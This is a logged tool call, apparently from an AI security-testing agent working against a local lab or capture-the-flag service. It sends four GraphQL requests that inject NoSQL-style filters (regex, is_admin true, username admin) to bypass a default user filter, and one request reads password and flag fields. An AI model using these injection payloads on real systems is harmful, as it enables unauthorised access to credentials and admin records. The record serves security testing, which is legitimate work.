# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"t2_default_filter_baseline_v2","params":{"body":"{\"query\":\"query { users(search: \\\"{\\\\\"email\\\\\": {\\\\\"$regex\\\\\": \\\\\".*@heytheregotrythis.com\\\\\"}, \\\\\"is_admin\\\\\": false}\\\", options: \\\"{}\\\") { username email } }\"}","content-type":"application/json","method":"POST","save-packet":true,"timeout":10,"url":"http://127.0.0.1:5003/api/users"},"reason":"重放前端默认过滤（is_admin:false）作为对照基线，验证默认响应不含 admin","tool_name":"do_http_request"},{"identifier":"t2_isadmin_true_filter","params":{"body":"{\"query\":\"query { users(search: \\\"{\\\\\"is_admin\\\\\": true}\\\", options: \\\"{}\\\") { username email } }\"}","content-type":"application/json","method":"POST","save-packet":true,"timeout":10,"url":"http://127.0.0.1:5003/api/users"},"reason":"用 search={\"is_admin\": true} 定向查询管理员记录，验证过滤条件可由客户端任意指定","tool_name":"do_http_request"},{"identifier":"t2_extra_fields_probe","params":{"body":"{\"query\":\"query { users(search: \\\"{}\\\", options: \\\"{}\\\") { username email flag password is_admin } }\"}","content-type":"application/json","method":"POST","save-packet":true,"timeout":10,"url":"http://127.0.0.1:5003/api/users"},"reason":"在 selection set 中追加 flag/password/is_admin 字段，探测是否可读出 admin 的敏感字段","tool_name":"do_http_request"},{"identifier":"t2_username_admin_filter","params":{"body":"{\"query\":\"query { users(search: \\\"{\\\\\"username\\\\\": \\\\\"admin\\\\\"}\\\", options: \\\"{}\\\") { username email } }\"}","content-type":"application/json","method":"POST","save-packet":true,"timeout":10,"url":"http://127.0.0.1:5003/api/users"},"reason":"用 username=admin 精确过滤查询，确认单用户过滤可用","tool_name":"do_http_request"}],"identifier":"bypass_filter_variants"}
```

